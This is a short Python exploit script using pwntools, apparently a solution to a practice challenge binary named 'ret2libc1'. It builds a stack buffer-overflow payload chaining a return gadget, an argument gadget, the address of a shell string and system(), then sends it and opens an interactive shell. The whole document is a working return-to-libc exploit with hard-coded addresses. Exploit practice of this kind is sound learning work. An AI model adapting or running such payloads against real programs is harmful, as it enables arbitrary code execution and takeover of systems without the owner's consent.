from pwn import *

context(os="linux", arch="amd64") 
p = process('./ret2libc1')
#gdb.attach(p)

sysaddr = 0x4010c0
gadget = 0x40121e
shaddr = 0x402004
retaddr = 0x401222
payload = b'a' * 0x78 + p64(retaddr) + p64(gadget) + p64(shaddr) + p64(sysaddr)

p.sendline(payload)
p.interactive()